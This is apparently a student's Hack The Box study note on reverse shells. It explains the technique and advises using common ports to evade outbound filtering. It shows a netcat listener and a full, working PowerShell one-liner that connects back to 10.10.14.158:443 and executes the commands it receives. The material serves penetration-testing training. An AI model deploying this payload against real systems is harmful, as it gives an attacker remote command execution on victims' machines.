
- With a `reverse shell`, the attack box will have a listener running, and the target will need to initiate the connection.

![[reverseshell.png]]

- This has a higher chance of success in the real world because a system admin might overlook outgoing connections from a system.
- [Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md) is one fantastic resource that contains a list of different commands, code, and even automated reverse shell generators we can use when practicing or on an actual engagement.

### Methodology

#### Server(attack box)

```shell-session
Kage2519@htb[/htb]$ sudo nc -lvnp 443
Listening on 0.0.0.0 443
```

**Note**: We may want to use common ports like this because when we initiate the connection to our listener, we want to ensure it does not get blocked going outbound through the OS firewall and at the network level.

- It's ideal to use whatever tools are native (living off the land) to the target we are trying to gain access to, towards achieving a reverse shell.

#### What to ask???

`What applications and shell languages are hosted on the target?`

- This is an excellent question to ask any time we are trying to establish a reverse shell.

##### Powershell One-Liner to establish a Reverse Shell

```cmd-session
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.158',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

This PowerShell code can also be called `shell code` or our `payload`.